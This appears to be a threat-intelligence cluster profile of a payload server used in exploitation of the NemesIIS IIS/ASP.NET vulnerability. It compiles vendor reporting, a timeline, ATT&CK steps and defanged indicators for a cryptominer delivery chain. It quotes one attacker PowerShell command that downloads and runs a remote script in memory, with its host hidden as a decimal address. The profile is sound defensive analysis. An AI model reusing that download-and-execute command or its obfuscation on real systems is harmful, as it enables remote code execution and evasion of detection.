# C-06: Multi-port payload server 180.71.194[.]241

**Cluster confidence:** medium · **CVE:** CVE-2026-142748 · **Last updated:** 2026-12-14

## Bottom line

We assess that two NemesIIS payload deliveries are probably (likely, 55–80%) linked through one payload server, 180.71.194[.]241. Huntress lists the miner-installing batch script `f` served from its port 4999 (and from 59.96.60[.]100:6767). Field Effect saw a PowerShell command download and run a script from its port 1999, with the address written as the decimal number 3024601841 to evade searches for the dotted form. Field Effect also relays Arctic Wolf and Elastic: the server serves payloads under `/s` on ports 4999, 5999 and 9999. Sophos's IOC CSV lists `/s` on ports 1999, 4999, 5999, 6999 and 9999, with two hashes of the file `s` from port 5999, and `f` on 59.96.60[.]100:6767. One operator is not shown, and what the port-1999 script does is not reported.

The medium grade covers Huntress's script `f` and its two delivery addresses, and Field Effect's decimal-address download, tied by one infrastructure overlap: the same server in the same days. Sophos's `/s` URLs on five ports and its two hashes of `s` from port 5999 are on the same server and carry the same grade; Sophos gives no date or activity for them. Nothing else ties them: Field Effect does not say what `/c` contains, and Huntress describes no incident for `f`. Huntress's other miner values, the `netsrv` miner hosts and the Figure 3c batch script, are possibly related (low, below).

- **Evidence base:** 2 independent observations: Field Effect's victim telemetry (one command; server count not given) and Huntress's IOC listing of `f` (vantage not stated). Arctic Wolf's and Elastic's sightings, relayed by Field Effect, are not processed and not counted. Sophos's IOC listing ("From Sophos telemetry"; no date, victim or activity) is a third vantage point on the server but may describe the same deliveries, so it is not counted as a further observation. The two addresses serving `f` are one delivery chain, not two observations.
- **Defined by:** shared infrastructure
- **Main alternative:** 180.71.194[.]241 is a compromised or rented host that several actors use as a file server, so the two deliveries share a host but not an operation. Hosting is not stated by any source, and nothing reported shows who controls the server.

## Vendor names

_How each source names this activity._

| Source | Name or label used | Link |
| --- | --- | --- |
| Huntress | Batch script `f` that installs the `netsrv` miner and its `tesst.json` config (IOC table) | [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet) |
| Sophos | No name: `/s` URLs on five ports and the file `s` (two SHA-1 hashes) in its IOC CSV | [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys) |
| Field Effect | "a payload download that hides its server address as a decimal number" (Update 8; the fifth payload delivery method) | [Field Effect, Update 8](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748) |

## Timeline (UTC)

_Dated events in time order._

| Time (UTC) | Event | Source | Observation |
| --- | --- | --- | --- |
| by 2026-12-10 | Huntress's IOC table and CSV list script `f` (SHA-256 `3759c835…`) served from hxxp://180.71.194[.]241:4999/s and hxxp://59.96.60[.]100:6767/f; the CSV also lists hxxp://180.71.194[.]241:5999/s | Huntress | publication (vantage not stated) |
| by 2026-12-11T15:50Z | Field Effect reports `cmd.exe /c start /b powershell -c "iWR -USEb hxxp://3024601841:1999/c\|ieX"` (Update 8) and relays Arctic Wolf and Elastic on ports 4999, 5999 and 9999 | Field Effect | ✔ observed (victim telemetry); ↪ relayed |
| 2026-12-10 to 2026-12-11 | Sophos's IOC CSV lists hxxp://180.71.194[.]241:5999/s with two hashes of `s` and hxxp://59.96.60[.]100:6767/f (2026-12-10), then `/s` on ports 9999, 1999, 6999 and 4999 and the `netsrv` and `tesst.json` URLs and hosts (2026-12-11) | Sophos | publication ("From Sophos telemetry") |

## Attack chain

_One row per step; legend: ✔ observed · ~ inferred · ↪ relayed · blank = not reported_

| Step | ATT&CK | Huntress | Field Effect |
| --- | --- | --- | --- |
| NemesIIS exploitation of the IIS worker | T1190 Exploit Public-Facing Application | | ~ (Field Effect's assessment of the vector) |
| Detached PowerShell download and in-memory run, address as a decimal number, abbreviated mixed-case aliases | T1059.001 PowerShell; T1027.010 Command Obfuscation; T1105 Ingress Tool Transfer | | ✔ |
| Batch script `f` downloaded from the server; Sophos lists two files `s` from port 5999 | T1105 Ingress Tool Transfer | ✔ (IOC table) | ↪ (payloads under `/s`, Arctic Wolf and Elastic) |
| `f` installs the `netsrv` miner and `tesst.json` config | T1496 Resource Hijacking | ✔ (IOC table) | |

## Infrastructure

_Defanged indicators only._

| Indicator (defanged) | Role | Hosting | First–last seen | Sources |
| --- | --- | --- | --- | --- |
| 180.71.194[.]241 | payload_host | not stated | not reported (first reported 2026-12-10) | Huntress, Field Effect, Sophos; Arctic Wolf and Elastic (relayed) |
| 180.71.194[.]241:1999, hxxp://3024601841:1999/c, hxxp://180.71.194[.]241:1999/s | payload_host, download_url | same server | not reported (first reported 2026-12-11) | Field Effect; Sophos (`/s`) |
| 180.71.194[.]241:4999, hxxp://180.71.194[.]241:4999/s | payload_host, download_url | same server | not reported (first reported 2026-12-10) | Huntress, Sophos; Field Effect (relayed) |
| 180.71.194[.]241:5999, hxxp://180.71.194[.]241:5999/s | payload_host, download_url | same server | not reported | Huntress (bulk CSV, no description); Sophos (two hashes of `s`); Field Effect (relayed) |
| hxxp://180.71.194[.]241:6999/s | download_url | same server | not reported (first reported 2026-12-11) | Sophos |
| 180.71.194[.]241:9999, hxxp://180.71.194[.]241:9999/s | payload_host, download_url | same server | not reported | Field Effect (relayed); Sophos (URL) |
| 59.96.60[.]100:6767, hxxp://59.96.60[.]100:6767/f | payload_host, download_url | not stated | not reported (first reported 2026-12-10) | Huntress, Sophos (URL) |

## Indicators and detections

- [indicators.md](../indicators.md): the 180.71.194[.]241 addresses and URLs, 59.96.60[.]100:6767 and its URL, the hash of `f`, Sophos's `/s` URLs on five ports and its two hashes of `s` are C-06 medium. The `netsrv` and `tesst.json` hosts, URLs and hashes and `C:\ProgramData\netsvc` are C-06 low (Possibly related), as are Sophos's rows for the same `netsrv` and `tesst.json` URLs and for the hosts 38.242.137[.]130 and 134.255.225[.]217. The bulk rows for port 5999 (Huntress) carry no cluster column.
- [detections.md](../detections.md): [D-21](../detections.md#d-21-download-url-with-a-numeric-host-in-a-command-line) (numeric-host URLs in command lines).

## Discrepancies and variants

_Where sources disagree or differ._

| Topic | Source | Says | CONFLICT or VARIANT |
| --- | --- | --- | --- |
| Address form | Field Effect | The command writes the server as 3024601841, its decimal form; Huntress and the relays write it dotted | VARIANT (same address) |
| Ports and paths | Huntress / Field Effect / Sophos | Huntress: `/s` on 4999 and 5999; Field Effect: `/c` on 1999 first-hand, and `/s` on 4999, 5999 and 9999 relayed; Sophos: `/s` on 1999, 4999, 5999, 6999 and 9999 | VARIANT |
| Content of `/s` | Huntress / Sophos | Huntress: `/s` on 4999 served the batch script `f` (SHA-256 `3759c835…`); Sophos: two different files `s` on 5999 (SHA-1 `18aae133…`, `2bbd56d0…`), hash types not comparable | VARIANT (the server may rotate files) |

## Possibly related

_Low-confidence links that do not make the activity a member._

| Activity | Evidence | Confidence | Sources |
| --- | --- | --- | --- |
| The `netsrv` miner hosts: `netsrv.exe` from 38.242.137[.]130:7000 and 134.255.225[.]217:8082 (two builds) and `tesst.json` from 134.255.225[.]217:8082, and the Update #3 batch-script miner (Figure 3c, image-read) that fetches from them and installs into `C:\ProgramData\netsvc` | Huntress's IOC table says `f` installs the `netsrv` miner and its `tesst.json` config, and these hosts serve files of those names; Huntress does not give `f`'s download URLs or say the Figure 3c script is `f`. Named payloads only, no shared host | low | [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys) lists the same two URLs and both hosts, with no description |

## Open questions and intelligence gaps

- **What `/c` serves:** Field Effect does not describe the port-1999 script; it may be `f` under another path or a different payload.
- **Who controls the server:** hosting is not stated by any source. An RDAP lookup and Arctic Wolf's and Elastic's reports (not processed) may say more.
- **Whether `f` is the Figure 3c script:** a copy of `f`'s content would show whether it fetches from the `netsrv` hosts, which would move them from Possibly related to members.
- **Victims of `f`:** Huntress describes no incident or host count for it.
- **What the two `s` files are:** Sophos lists their hashes without a description; whether either is `f` cannot be checked across hash types.

## Sources

- [Huntress: Exploitation of NemesIIS (CVE-2026-142748) Targets IIS Servers Running ASP.NET](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet), IOC table, and [IOC CSV, commit 26d6787](https://github.com/huntresslabs/threat-intel/blob/26d6787bc08e430548d4a60cf22d23440989c714/2026/2026-12/20261210_IoC_NemesIIS.csv)
- [Field Effect: Mass exploitation of NemesIIS (CVE-2026-142748) against IIS servers](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748), Update 8 (2026-12-11), Payload delivery and IOC table
- [Sophos: NemesIIS (CVE-2026-142748) exploitation targets ASP.NET machine keys](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys), IOC CSV (2026-12-10 and 2026-12-11)
